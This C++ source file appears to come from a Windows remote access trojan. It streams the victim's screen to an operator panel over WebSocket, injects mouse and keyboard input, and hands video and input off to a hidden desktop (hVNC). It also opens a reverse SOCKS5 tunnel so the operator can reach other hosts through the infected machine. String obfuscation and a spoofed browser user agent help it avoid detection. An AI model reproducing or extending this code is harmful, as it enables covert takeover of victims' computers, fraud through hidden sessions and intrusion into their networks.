// language: C++, file: screen_stream.cpp, target: Windows 10/11, MinGW g++ -std=c++20
//
// Protocolo (igual ao que o painel/stream.mjs espera):
//   video  GET /ws/agent?token=..&id=..   binario: [0x01][seq u32][w u16][h u16][q u8][len u32][jpeg]
//                                         texto:   {"t":"hello","w":..,"h":..,"state":".."}
//                                                  {"t":"state","value":"locked|secure|ok"}
//                                                  {"t":"tick"}
//   input  GET /ws/ctrl?token=..&id=..    texto:   {"t":"cfg","fps":20,"quality":62,"scale":0.75}
//                                                  {"t":"in","type":"input_mouse","payload":{..}}
//                                                  {"t":"ka"}
//
// A qualidade se ajusta sozinha pelo tempo de encode+envio: link ruim baixa a
// qualidade antes de o dj ver travamento.

#include "screen_stream.h"
#include "crypto.h"
#include "hvnc.h"
#include "tls_pin.h"

#include <windows.h>
#include <winhttp.h>

#include <algorithm>
#include <atomic>
#include <cctype>
#include <chrono>
#include <cmath>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <mutex>
#include <string>
#include <thread>
#include <utility>
#include <vector>

#include "screen_capture.h"
#include <map>
#include <ws2tcpip.h>
#include <memory>

namespace {

std::atomic<bool> g_running{false};
std::atomic<bool> g_video_online{false};
std::atomic<int> g_target_fps{20};
std::atomic<int> g_quality{62};
std::atomic<int> g_scale{75};
std::atomic<int> g_monitor{0};
std::atomic<bool> g_watching{true};

std::mutex g_start_lock;
std::thread g_video_thread;
std::thread g_ctrl_thread;
std::wstring g_server;
std::wstring g_token;
std::wstring g_agent_id;

struct endpoint {
    std::wstring host;
    INTERNET_PORT port = 443;
    bool secure = true;
};

bool parse_server(const std::wstring& url, endpoint& out) {
    if (url.empty()) return false;
    URL_COMPONENTS components = {};
    components.dwStructSize = sizeof(components);
    components.dwHostNameLength = static_cast<DWORD>(-1);
    components.dwSchemeLength = static_cast<DWORD>(-1);
    if (!WinHttpCrackUrl(url.c_str(), static_cast<DWORD>(url.size()), 0,
                         &components)) {
        return false;
    }
    if (!components.lpszHostName || components.dwHostNameLength == 0) return false;
    out.host.assign(components.lpszHostName, components.dwHostNameLength);
    out.port = components.nPort ? components.nPort : 443;
    out.secure = components.nScheme == INTERNET_SCHEME_HTTPS;
    return true;
}

std::wstring url_encode(const std::wstring& value) {
    static const wchar_t* hex = L"0123456789ABCDEF";
    std::wstring out;
    out.reserve(value.size() * 3);
    for (const wchar_t ch : value) {
        const bool plain = (ch >= L'a' && ch <= L'z') || (ch >= L'A' && ch <= L'Z') ||
                           (ch >= L'0' && ch <= L'9') || ch == L'-' || ch == L'_' ||
                           ch == L'.' || ch == L'~';
        if (plain) {
            out.push_back(ch);
        } else if (ch < 128) {
            out.push_back(L'%');
            out.push_back(hex[(ch >> 4) & 0xf]);
            out.push_back(hex[ch & 0xf]);
        }
    }
    return out;
}

// ---------------------------------------------------------------- websocket

struct ws_link {
    HINTERNET session = nullptr;
    HINTERNET connection = nullptr;
    HINTERNET websocket = nullptr;

    bool open(const endpoint& target, const std::wstring& path) {
        close();

        session = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                              WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                              WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!session) return false;
        // 15s de recepcao: o painel manda "ka" a cada 5s no canal de input
        WinHttpSetTimeouts(session, 10000, 10000, 20000, 15000);

        connection = WinHttpConnect(session, target.host.c_str(), target.port, 0);
        if (!connection) {
            close();
            return false;
        }

        HINTERNET request = WinHttpOpenRequest(
            connection, L"GET", path.c_str(), nullptr, WINHTTP_NO_REFERER,
            WINHTTP_DEFAULT_ACCEPT_TYPES, target.secure ? WINHTTP_FLAG_SECURE : 0);
        if (!request) {
            close();
            return false;
        }

        BOOL ok = TRUE;
        if (target.secure) {
            std::string tls_err;
            if (!tls_apply_request(request, &tls_err)) {
                WinHttpCloseHandle(request);
                close();
                return false;
            }
        }
        ok = WinHttpSetOption(request, WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET,
                              nullptr, 0);
        if (ok) {
            ok = WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                    WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
        }
        if (ok) ok = WinHttpReceiveResponse(request, nullptr);
        if (ok && target.secure) {
            const std::string pin = tls_pin_from_env();
            if (!pin.empty()) {
                std::string pin_error;
                if (!tls_pin_verify(request, pin, &pin_error)) {
                    WinHttpCloseHandle(request);
                    close();
                    return false;
                }
            }
        }

        DWORD status = 0;
        DWORD size = sizeof(status);
        if (ok) {
            WinHttpQueryHeaders(request,
                                WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                WINHTTP_HEADER_NAME_BY_INDEX, &status, &size,
                                WINHTTP_NO_HEADER_INDEX);
        }
        if (!ok || status != 101) {
            WinHttpCloseHandle(request);
            close();
            return false;
        }

        websocket = WinHttpWebSocketCompleteUpgrade(request, 0);
        WinHttpCloseHandle(request);
        if (!websocket) {
            close();
            return false;
        }
        return true;
    }

    void close() {
        if (websocket) {
            WinHttpWebSocketClose(websocket, 1000, nullptr, 0);
            WinHttpCloseHandle(websocket);
            websocket = nullptr;
        }
        if (connection) {
            WinHttpCloseHandle(connection);
            connection = nullptr;
        }
        if (session) {
            WinHttpCloseHandle(session);
            session = nullptr;
        }
    }

    bool alive() const { return websocket != nullptr; }

    bool send_text(const std::string& text) {
        if (!websocket) return false;
        const DWORD error = WinHttpWebSocketSend(
            websocket, WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE,
            const_cast<char*>(text.data()), static_cast<DWORD>(text.size()));
        return error == ERROR_SUCCESS;
    }

    bool send_binary(const void* data, size_t length) {
        if (!websocket) return false;
        const DWORD error = WinHttpWebSocketSend(
            websocket, WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE,
            const_cast<void*>(data), static_cast<DWORD>(length));
        return error == ERROR_SUCCESS;
    }

    // 1 = mensagem, 0 = canal fechado, -1 = erro
    int receive(std::string& out) {
        out.clear();
        if (!websocket) return -1;
        for (;;) {
            char buffer[4096];
            DWORD read = 0;
            WINHTTP_WEB_SOCKET_BUFFER_TYPE kind =
                WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE;
            const DWORD error = WinHttpWebSocketReceive(
                websocket, buffer, sizeof(buffer), &read, &kind);
            if (error != ERROR_SUCCESS) return -1;
            switch (kind) {
                case WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE:
                case WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE:
                    out.append(buffer, read);
                    return 1;
                case WINHTTP_WEB_SOCKET_UTF8_FRAGMENT_BUFFER_TYPE:
                case WINHTTP_WEB_SOCKET_BINARY_FRAGMENT_BUFFER_TYPE:
                    out.append(buffer, read);
                    continue;
                case WINHTTP_WEB_SOCKET_CLOSE_BUFFER_TYPE:
                    return 0;
                default:
                    continue;
            }
        }
    }
};

// ---------------------------------------------------------------- json minimo

size_t find_key(const std::string& json, const char* key) {
    const std::string needle = std::string("\"") + key + "\"";
    size_t position = json.find(needle);
    if (position == std::string::npos) return position;
    position = json.find(':', position + needle.size());
    if (position == std::string::npos) return position;
    ++position;
    while (position < json.size() &&
           (json[position] == ' ' || json[position] == '\t' ||
            json[position] == '\n' || json[position] == '\r')) {
        ++position;
    }
    return position;
}

std::string json_text(const std::string& json, const char* key) {
    size_t position = find_key(json, key);
    if (position == std::string::npos || position >= json.size()) return {};
    if (json[position] != '"') return {};
    ++position;
    std::string value;
    while (position < json.size() && json[position] != '"') {
        if (json[position] == '\\' && position + 1 < json.size()) {
            ++position;
            switch (json[position]) {
                case 'n': value.push_back('\n'); break;
                case 't': value.push_back('\t'); break;
                case 'r': value.push_back('\r'); break;
                case 'u': {
                    // nao ha texto unicode vindo do painel neste canal
                    position += 4;
                    break;
                }
                default: value.push_back(json[position]); break;
            }
        } else {
            value.push_back(json[position]);
        }
        ++position;
    }
    return value;
}

double json_value(const std::string& json, const char* key, double fallback) {
    const size_t position = find_key(json, key);
    if (position == std::string::npos || position >= json.size()) return fallback;
    const char* start = json.c_str() + position;
    char* end = nullptr;
    const double value = std::strtod(start, &end);
    if (end == start) return fallback;
    return value;
}

bool json_bool(const std::string& json, const char* key, bool fallback) {
    const size_t position = find_key(json, key);
    if (position == std::string::npos || position >= json.size()) return fallback;
    if (json.compare(position, 4, "true") == 0) return true;
    if (json.compare(position, 5, "false") == 0) return false;
    return fallback;
}

std::string json_object(const std::string& json, const char* key) {
    size_t position = find_key(json, key);
    if (position == std::string::npos || position >= json.size()) return {};
    if (json[position] != '{') return {};
    int depth = 0;
    const size_t begin = position;
    for (; position < json.size(); ++position) {
        if (json[position] == '{') ++depth;
        if (json[position] == '}') {
            --depth;
            if (depth == 0) {
                ++position;
                return json.substr(begin, position - begin);
            }
        }
    }
    return {};
}

// ---------------------------------------------------------------- input

WORD virtual_key(const std::string& code) {
    if (code.rfind("Key", 0) == 0 && code.size() == 4) {
        return static_cast<WORD>(std::toupper(static_cast<unsigned char>(code[3])));
    }
    if (code.rfind("Digit", 0) == 0 && code.size() == 6) {
        return static_cast<WORD>(code[5]);
    }
    if (code.rfind("Numpad", 0) == 0 && code.size() == 7 &&
        std::isdigit(static_cast<unsigned char>(code[6]))) {
        return static_cast<WORD>(VK_NUMPAD0 + code[6] - '0');
    }
    if (code.rfind("F", 0) == 0 && code.size() <= 3) {
        const int number = std::atoi(code.c_str() + 1);
        if (number >= 1 && number <= 24) {
            return static_cast<WORD>(VK_F1 + number - 1);
        }
    }
    static const std::pair<const char*, WORD> keys[] = {
        {"Enter", VK_RETURN}, {"NumpadEnter", VK_RETURN},
        {"Escape", VK_ESCAPE}, {"Tab", VK_TAB},
        {"Backspace", VK_BACK}, {"Delete", VK_DELETE},
        {"Insert", VK_INSERT}, {"Home", VK_HOME}, {"End", VK_END},
        {"PageUp", VK_PRIOR}, {"PageDown", VK_NEXT},
        {"ArrowLeft", VK_LEFT}, {"ArrowRight", VK_RIGHT},
        {"ArrowUp", VK_UP}, {"ArrowDown", VK_DOWN},
        {"Space", VK_SPACE}, {"ControlLeft", VK_LCONTROL},
        {"ControlRight", VK_RCONTROL}, {"ShiftLeft", VK_LSHIFT},
        {"ShiftRight", VK_RSHIFT}, {"AltLeft", VK_LMENU},
        {"AltRight", VK_RMENU}, {"MetaLeft", VK_LWIN},
        {"MetaRight", VK_RWIN}, {"CapsLock", VK_CAPITAL},
        {"Minus", VK_OEM_MINUS}, {"Equal", VK_OEM_PLUS},
        {"BracketLeft", VK_OEM_4}, {"BracketRight", VK_OEM_6},
        {"Backslash", VK_OEM_5}, {"Semicolon", VK_OEM_1},
        {"Quote", VK_OEM_7}, {"Comma", VK_OEM_COMMA},
        {"Period", VK_OEM_PERIOD}, {"Slash", VK_OEM_2},
        {"Backquote", VK_OEM_3}, {"PrintScreen", VK_SNAPSHOT},
    };
    for (const auto& entry : keys) {
        if (code == entry.first) return entry.second;
    }
    return 0;
}

void send_mouse(const std::string& payload) {
    const double x = std::clamp(json_value(payload, "x", 0.0), 0.0, 1.0);
    const double y = std::clamp(json_value(payload, "y", 0.0), 0.0, 1.0);
    const std::string action = json_text(payload, "action");
    const int button = static_cast<int>(json_value(payload, "button", 0.0));

    INPUT move = {};
    move.type = INPUT_MOUSE;
    move.mi.dx = static_cast<LONG>(x * 65535.0);
    move.mi.dy = static_cast<LONG>(y * 65535.0);
    move.mi.dwFlags = MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE | MOUSEEVENTF_VIRTUALDESK;
    SendInput(1, &move, sizeof(move));

    if (action == "wheel") {
        INPUT wheel = {};
        wheel.type = INPUT_MOUSE;
        wheel.mi.mouseData =
            static_cast<DWORD>(static_cast<LONG>(json_value(payload, "delta", 0.0)));
        wheel.mi.dwFlags = MOUSEEVENTF_WHEEL;
        SendInput(1, &wheel, sizeof(wheel));
        return;
    }

    const DWORD down_flag = button == 1   ? MOUSEEVENTF_RIGHTDOWN
                            : button == 2 ? MOUSEEVENTF_MIDDLEDOWN
                                          : MOUSEEVENTF_LEFTDOWN;
    const DWORD up_flag = button == 1   ? MOUSEEVENTF_RIGHTUP
                          : button == 2 ? MOUSEEVENTF_MIDDLEUP
                                        : MOUSEEVENTF_LEFTUP;

    if (action == "down" || action == "click") {
        INPUT event = {};
        event.type = INPUT_MOUSE;
        event.mi.dwFlags = down_flag;
        SendInput(1, &event, sizeof(event));
    }
    if (action == "up" || action == "click") {
        INPUT event = {};
        event.type = INPUT_MOUSE;
        event.mi.dwFlags = up_flag;
        SendInput(1, &event, sizeof(event));
    }
}

void send_key(const std::string& payload) {
    const WORD key = virtual_key(json_text(payload, "code"));
    if (!key) return;
    const bool down = json_bool(payload, "down", true);
    INPUT event = {};
    event.type = INPUT_KEYBOARD;
    event.ki.wVk = key;
    event.ki.wScan = static_cast<WORD>(MapVirtualKeyW(key, MAPVK_VK_TO_VSC));
    event.ki.dwFlags = down ? 0 : KEYEVENTF_KEYUP;
    if (key == VK_RMENU) event.ki.dwFlags |= KEYEVENTF_EXTENDEDKEY;
    SendInput(1, &event, sizeof(event));
}

void send_text(const std::string& payload) {
    const std::string text = json_text(payload, "text");
    if (text.empty()) return;
    const int needed = MultiByteToWideChar(CP_UTF8, 0, text.data(),
                                           static_cast<int>(text.size()), nullptr, 0);
    if (needed <= 0) return;
    std::wstring wide(static_cast<size_t>(needed), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, text.data(), static_cast<int>(text.size()),
                        wide.data(), needed);

    std::vector<INPUT> events;
    events.reserve(wide.size() * 2);
    for (const wchar_t ch : wide) {
        INPUT down = {};
        down.type = INPUT_KEYBOARD;
        down.ki.wVk = 0;
        down.ki.wScan = ch;
        down.ki.dwFlags = KEYEVENTF_UNICODE;
        events.push_back(down);

        INPUT up = down;
        up.ki.dwFlags = KEYEVENTF_UNICODE | KEYEVENTF_KEYUP;
        events.push_back(up);
    }
    if (!events.empty()) {
        SendInput(static_cast<UINT>(events.size()), events.data(), sizeof(INPUT));
    }
}

// ---------------------------------------------------------------- threads

void report_state(ws_link& link, const char* value, std::string& last) {
    if (!link.alive()) return;
    if (last == value) return;
    link.send_text(std::string("{\"t\":\"state\",\"value\":\"") + value + "\"}");
    last = value;
}

std::string frame_packet(std::uint32_t seq, int width, int height, int quality,
                         const std::vector<unsigned char>& jpeg) {
    std::string packet;
    packet.resize(14);
    packet[0] = 0x01;
    packet[1] = static_cast<char>(seq & 0xff);
    packet[2] = static_cast<char>((seq >> 8) & 0xff);
    packet[3] = static_cast<char>((seq >> 16) & 0xff);
    packet[4] = static_cast<char>((seq >> 24) & 0xff);
    packet[5] = static_cast<char>(width & 0xff);
    packet[6] = static_cast<char>((width >> 8) & 0xff);
    packet[7] = static_cast<char>(height & 0xff);
    packet[8] = static_cast<char>((height >> 8) & 0xff);
    packet[9] = static_cast<char>(quality & 0xff);
    const std::uint32_t size = static_cast<std::uint32_t>(jpeg.size());
    packet[10] = static_cast<char>(size & 0xff);
    packet[11] = static_cast<char>((size >> 8) & 0xff);
    packet[12] = static_cast<char>((size >> 16) & 0xff);
    packet[13] = static_cast<char>((size >> 24) & 0xff);
    packet.append(reinterpret_cast<const char*>(jpeg.data()), jpeg.size());
    return packet;
}

void video_loop(endpoint target) {
    const std::wstring path = XOBFW(L"/ws/agent?token=")+ url_encode(g_token) +
                              L"&id=" + url_encode(g_agent_id);
    ws_link link;
    std::string last_state = "unknown";
    std::uint32_t sequence = 0;
    int failures = 0;
    auto last_tick = std::chrono::steady_clock::now();
    screen_capture::raw_frame frame;   // fora do laco: reaproveita o buffer

    while (g_running.load()) {
        if (!link.alive()) {
            if (!link.open(target, path)) {
                ++failures;
                g_video_online.store(false);
                const int wait = std::min(15000, 800 * failures);
                for (int i = 0; i < wait / 100 && g_running.load(); ++i) {
                    std::this_thread::sleep_for(std::chrono::milliseconds(100));
                }
                continue;
            }
            failures = 0;
            g_video_online.store(true);
            screen_capture::configure(g_monitor.load(), g_scale.load());
            link.send_text("{\"t\":\"hello\",\"w\":0,\"h\":0,\"state\":\"ok\"}");
            last_state = "unknown";
        }

        const int fps = std::max(1, g_target_fps.load());
        const auto frame_budget = std::chrono::milliseconds(1000 / fps);
        const auto started = std::chrono::steady_clock::now();

        // HVNC ativo: o video vira o desktop oculto. Mesmo pacote, mesmo canal,
        // mesma tela no painel — o operador nem percebe a troca de fonte.
        if (hvnc::active()) {
            const hvnc::frame_info hidden = hvnc::latest();
            if (hidden.jpeg_base64.empty() || hidden.width <= 0) {
                std::this_thread::sleep_for(std::chrono::milliseconds(150));
                continue;
            }
            std::vector<unsigned char> jpeg = b64_decode(hidden.jpeg_base64);
            if (jpeg.empty()) {
                std::this_thread::sleep_for(std::chrono::milliseconds(150));
                continue;
            }
            ++sequence;
            const std::string packet =
                frame_packet(sequence, hidden.width, hidden.height, 70, jpeg);
            if (!link.send_binary(packet.data(), packet.size())) {
                link.close();
                g_video_online.store(false);
                continue;
            }
            report_state(link, "ok", last_state);
            std::this_thread::sleep_for(std::chrono::milliseconds(200));
            continue;
        }

        screen_capture::configure(g_monitor.load(), g_scale.load());
        const screen_capture::state_code code = screen_capture::grab(frame);

        if (code == screen_capture::state_code::secure_desktop) {
            report_state(link, "secure", last_state);
            std::this_thread::sleep_for(std::chrono::milliseconds(300));
            continue;
        }
        if (code == screen_capture::state_code::access_lost) {
            report_state(link, "locked", last_state);
            std::this_thread::sleep_for(std::chrono::milliseconds(350));
            continue;
        }
        if (code == screen_capture::state_code::no_change || !frame.changed) {
            report_state(link, "ok", last_state);
            // tela parada: nada de quadro, mas o painel precisa saber que o
            // canal esta vivo (senao ele derruba por silencio em 60s)
            const auto now = std::chrono::steady_clock::now();
            if (now - last_tick > std::chrono::seconds(10)) {
                last_tick = now;
                if (!link.send_text("{\"t\":\"tick\"}")) {
                    link.close();
                    g_video_online.store(false);
                    continue;
                }
            }
            // nada mudou: nao gasta CPU nem banda, so olha de novo em breve
            std::this_thread::sleep_for(std::chrono::milliseconds(
                g_watching.load() ? 40 : 250));
            continue;
        }

        report_state(link, "ok", last_state);

        const int quality = std::clamp(g_quality.load(), 20, 95);
        std::vector<unsigned char> jpeg;
        const auto encode_start = std::chrono::steady_clock::now();
        if (!screen_capture::encode_jpeg(frame, quality, jpeg)) {
            std::this_thread::sleep_for(std::chrono::milliseconds(120));
            continue;
        }
        const auto encode_end = std::chrono::steady_clock::now();

        ++sequence;
        const std::string packet =
            frame_packet(sequence, frame.width, frame.height, quality, jpeg);
        if (!link.send_binary(packet.data(), packet.size())) {
            link.close();
            g_video_online.store(false);
            continue;
        }

        // ajuste fino: link apertado derruba qualidade antes de travar o video
        const auto cost = std::chrono::duration_cast<std::chrono::milliseconds>(
                              encode_end - encode_start)
                              .count();
        const int bytes = static_cast<int>(jpeg.size());
        int quality_now = g_quality.load();
        if (bytes > 220 * 1024 || cost > 70) {
            quality_now = std::max(30, quality_now - 4);
            g_quality.store(quality_now);
        } else if (bytes < 70 * 1024 && cost < 28) {
            quality_now = std::min(85, quality_now + 2);
            g_quality.store(quality_now);
        }

        if (!g_watching.load()) {
            std::this_thread::sleep_for(std::chrono::milliseconds(300));
        } else {
            const auto spent = std::chrono::steady_clock::now() - started;
            if (spent < frame_budget) {
                std::this_thread::sleep_for(frame_budget - spent);
            }
        }
    }

    link.close();
    g_video_online.store(false);
}

void apply_cfg(const std::string& message, ws_link& link) {
    (void)link;
    if (message.find("\"t\":\"cfg\"") == std::string::npos) return;
    const double fps = json_value(message, "fps", 0.0);
    const double quality = json_value(message, "quality", 0.0);
    const double scale = json_value(message, "scale", 0.0);
    const bool watching = json_bool(message, "watching", true);

    if (fps >= 1 && fps <= 60) g_target_fps.store(static_cast<int>(fps));
    if (quality >= 15 && quality <= 95) g_quality.store(static_cast<int>(quality));
    const double monitor = json_value(message, "monitor", -1.0);
    if (monitor >= 0.0 && monitor <= 7.0) {
        g_monitor.store(static_cast<int>(monitor));
    }
    if (scale > 0.05 && scale <= 1.0) {
        g_scale.store(static_cast<int>(scale * 100.0 + 0.5));
    }
    g_watching.store(watching);
}

// ---------------------------------------------------------------- socks5
// Tunel SOCKS5 reverso: o painel pede "abre host:porta", o agente conecta e
// bombeia bytes pelo canal de controle. Nenhuma porta aberta no alvo.
struct socks_tunnel {
    SOCKET socket = INVALID_SOCKET;
    std::atomic<bool> alive{true};
};

std::mutex g_socks_mutex;
std::map<std::string, std::shared_ptr<socks_tunnel>> g_socks;
std::mutex g_ctrl_send_mutex;
ws_link* g_ctrl_link = nullptr;

void socks_send(const std::string& message) {
    std::lock_guard<std::mutex> lock(g_ctrl_send_mutex);
    if (g_ctrl_link) g_ctrl_link->send_text(message);
}

void socks_worker(std::shared_ptr<socks_tunnel> tunnel, std::string id) {
    std::vector<char> buffer(16384);
    while (tunnel->alive.load()) {
        const int got = ::recv(tunnel->socket, buffer.data(),
                               static_cast<int>(buffer.size()), 0);
        if (got <= 0) break;
        const std::string chunk(buffer.data(), static_cast<size_t>(got));
        const std::vector<unsigned char> bytes(chunk.begin(), chunk.end());
        socks_send("{\"t\":\"socks_data\",\"id\":\"" + id + "\",\"b\":\"" +
                   b64_encode(bytes) + "\"}");
    }
    socks_send("{\"t\":\"socks_close\",\"id\":\"" + id + "\"}");
    std::lock_guard<std::mutex> lock(g_socks_mutex);
    g_socks.erase(id);
}

void socks_handle(const std::string& message, ws_link& link) {
    const std::string type = json_text(message, "t");
    const std::string id = json_text(message, "id");
    if (id.empty()) return;

    if (type == "socks_open") {
        const std::string host = json_text(message, "host");
        const int port = static_cast<int>(json_value(message, "port", 0.0));
        static std::once_flag wsa_once;
        std::call_once(wsa_once, []() {
            WSADATA data = {};
            WSAStartup(MAKEWORD(2, 2), &data);
        });
        if (host.empty() || port <= 0 || port > 65535) {
            link.send_text("{\"t\":\"socks_open\",\"id\":\"" + id + "\",\"ok\":false}");
            return;
        }
        addrinfo hints = {};
        hints.ai_family = AF_INET;
        hints.ai_socktype = SOCK_STREAM;
        addrinfo* found = nullptr;
        const std::string port_text = std::to_string(port);
        if (getaddrinfo(host.c_str(), port_text.c_str(), &hints, &found) != 0 || !found) {
            link.send_text("{\"t\":\"socks_open\",\"id\":\"" + id + "\",\"ok\":false}");
            return;
        }
        SOCKET raw = ::socket(found->ai_family, found->ai_socktype, found->ai_protocol);
        const bool connected = raw != INVALID_SOCKET &&
                               ::connect(raw, found->ai_addr,
                                         static_cast<int>(found->ai_addrlen)) == 0;
        freeaddrinfo(found);
        if (!connected) {
            if (raw != INVALID_SOCKET) closesocket(raw);
            link.send_text("{\"t\":\"socks_open\",\"id\":\"" + id + "\",\"ok\":false}");
            return;
        }
        auto tunnel = std::make_shared<socks_tunnel>();
        tunnel->socket = raw;
        {
            std::lock_guard<std::mutex> lock(g_socks_mutex);
            g_socks[id] = tunnel;
        }
        std::thread(socks_worker, tunnel, id).detach();
        link.send_text("{\"t\":\"socks_open\",\"id\":\"" + id + "\",\"ok\":true}");
        return;
    }

    std::shared_ptr<socks_tunnel> tunnel;
    {
        std::lock_guard<std::mutex> lock(g_socks_mutex);
        const auto found = g_socks.find(id);
        if (found == g_socks.end()) return;
        tunnel = found->second;
    }
    if (type == "socks_data") {
        const std::string encoded = json_text(message, "b");
        const std::vector<unsigned char> raw = b64_decode(encoded);
        if (!raw.empty()) {
            ::send(tunnel->socket, reinterpret_cast<const char*>(raw.data()),
                   static_cast<int>(raw.size()), 0);
        }
        return;
    }
    if (type == "socks_close") {
        tunnel->alive.store(false);
        closesocket(tunnel->socket);
        std::lock_guard<std::mutex> lock(g_socks_mutex);
        g_socks.erase(id);
    }
}
void ctrl_loop(endpoint target) {
    const std::wstring path = XOBFW(L"/ws/ctrl?token=")+ url_encode(g_token) +
                              L"&id=" + url_encode(g_agent_id);
    ws_link link;
    {
        // o worker do tunel SOCKS manda por este ponteiro; sem ele o open
        // responde mas nenhum byte volta
        std::lock_guard<std::mutex> lock(g_ctrl_send_mutex);
        g_ctrl_link = &link;
    }
    int failures = 0;

    while (g_running.load()) {
        if (!link.alive()) {
            if (!link.open(target, path)) {
                ++failures;
                const int wait = std::min(15000, 700 * failures);
                for (int i = 0; i < wait / 100 && g_running.load(); ++i) {
                    std::this_thread::sleep_for(std::chrono::milliseconds(100));
                }
                continue;
            }
            failures = 0;
        }

        std::string message;
        const int result = link.receive(message);
        if (result <= 0) {
            link.close();
            continue;
        }
        if (message.find("\"t\":\"ka\"") != std::string::npos) continue;
        if (message.find("\"t\":\"cfg\"") != std::string::npos) {
            apply_cfg(message, link);
            continue;
        }
        if (message.find("\"t\":\"socks_") != std::string::npos) {
            socks_handle(message, link);
            continue;
        }
        if (message.find("\"t\":\"in\"") != std::string::npos) {
            const std::string type = json_text(message, "type");
            const std::string payload = json_object(message, "payload");
            if (hvnc::active()) {
                const hvnc::frame_info hidden = hvnc::latest();
                if (type == "input_mouse") {
                    const double nx = std::clamp(json_value(payload, "x", 0.0), 0.0, 1.0);
                    const double ny = std::clamp(json_value(payload, "y", 0.0), 0.0, 1.0);
                    const int px = static_cast<int>(nx * (hidden.width > 0 ? hidden.width : 1));
                    const int py = static_cast<int>(ny * (hidden.height > 0 ? hidden.height : 1));
                    const std::string action = json_text(payload, "action");
                    const int button = static_cast<int>(json_value(payload, "button", 0.0));
                    if (action == "move" || action == "wheel") hvnc::input_move(px, py);
                    else if (action == "down" || action == "click") hvnc::input_button(px, py, button, true);
                    else if (action == "up" || action == "click") hvnc::input_button(px, py, button, false);
                } else if (type == "input_key") {
                    hvnc::input_key(virtual_key(json_text(payload, "code")),
                                    json_bool(payload, "down", true));
                } else if (type == "input_text") {
                    const std::string text = json_text(payload, "text");
                    const int needed = MultiByteToWideChar(CP_UTF8, 0, text.data(),
                                                           static_cast<int>(text.size()), nullptr, 0);
                    if (needed > 0) {
                        std::wstring wide(static_cast<size_t>(needed), L'\0');
                        MultiByteToWideChar(CP_UTF8, 0, text.data(),
                                            static_cast<int>(text.size()), wide.data(), needed);
                        hvnc::input_text(wide);
                    }
                }
            } else if (type == "input_mouse") {
                send_mouse(payload);
            } else if (type == "input_key") {
                send_key(payload);
            } else if (type == "input_text") {
                send_text(payload);
            }
        }
    }

    link.close();
}

}  // namespace

bool screen_stream_start(const std::wstring& server, const std::wstring& token,
                         const std::wstring& agent_id) {
    endpoint target;
    if (!parse_server(server, target)) return false;

    // stop() pega o mesmo mutex: encerra antes de travar, nunca dentro
    screen_stream_stop();

    std::lock_guard<std::mutex> guard(g_start_lock);
    g_server = server;
    g_token = token;
    g_agent_id = agent_id;
    g_running.store(true);
    g_watching.store(true);

    g_video_thread = std::thread(video_loop, target);
    g_ctrl_thread = std::thread(ctrl_loop, target);
    return true;
}

bool screen_stream_start_ctrl(const std::wstring& server, const std::wstring& token,
                              const std::wstring& agent_id) {
    endpoint target;
    if (!parse_server(server, target)) return false;
    std::lock_guard<std::mutex> guard(g_start_lock);
    if (g_ctrl_thread.joinable()) return true;
    g_server = server;
    g_token = token;
    g_agent_id = agent_id;
    g_running.store(true);
    g_ctrl_thread = std::thread(ctrl_loop, target);
    return true;
}

void screen_stream_stop() {
    std::lock_guard<std::mutex> guard(g_start_lock);
    if (!g_running.exchange(false)) return;

    // os threads saem no proximo ciclo; join para nao vazar handle
    if (g_video_thread.joinable()) g_video_thread.join();
    if (g_ctrl_thread.joinable()) g_ctrl_thread.join();

    screen_capture::shutdown();
    g_video_online.store(false);
    g_target_fps.store(20);
    g_quality.store(62);
    g_scale.store(75);
    g_watching.store(true);
}

bool screen_stream_active() { return g_video_online.load(); }

int screen_stream_fps() { return g_running.load() ? g_target_fps.load() : 0; }
